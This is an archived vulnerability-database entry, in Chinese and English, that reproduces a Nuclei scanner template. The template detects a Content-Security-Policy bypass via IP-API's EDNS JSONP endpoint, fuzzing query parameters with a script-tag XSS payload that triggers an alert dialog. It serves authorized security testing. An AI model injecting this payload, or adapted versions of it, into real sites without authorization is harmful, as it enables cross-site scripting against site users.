---
title: 'ip-api-edns-csp-bypass: Content-Security-Policy Bypass - IP-API EDNS'
cve: ''
severity: 中危
type: ''
vendor: ''
product: IP API EDNS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ip-api-edns-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/N5Zeqek5GNNV1WWCMBLLO6XJDGH3pWOp4tGjKx-GqroVWqVzJyMF8W-CFZa-O1l08yOfVF_NNaxLAG8VV356ryjJuSwRzP2Wh80NxnzdGonRteVDJ1dKHAo
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://ip-api.com/docs/dns
---

# ip-api-edns-csp-bypass: Content-Security-Policy Bypass - IP-API EDNS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N5Zeqek5GNNV1WWCMBLLO6XJDGH3pWOp4tGjKx-GqroVWqVzJyMF8W-CFZa-O1l08yOfVF_NNaxLAG8VV356ryjJuSwRzP2Wh80NxnzdGonRteVDJ1dKHAo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：IP API EDNS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ip-api-edns-csp-bypass

info:
  name: Content-Security-Policy Bypass - IP-API EDNS
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ip-api-edns,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ip-api.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ip_api_edns_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://raae2vza0snymz9cm3r8ix74bs71vdlz.edns.ip-api.com/json?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ip_api_edns_csp_xss == true"
# digest: 4a0a00473045022004e90c3b1aeacbdb0ee1bdfba754dd7a8cceb1af510a1f8fcdc57eae9288dd32022100ce2d1e4b32ae142c8615fc92a62816d52636dbd1010e129291d8a8295be79a7e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ip-api-edns-csp-bypass-content-security-policy-bypass-ip-api-edns.yaml`](../../pocs/2025/2025_ip-api-edns-csp-bypass-content-security-policy-bypass-ip-api-edns.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ip-api-edns-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://ip-api.com/docs/dns
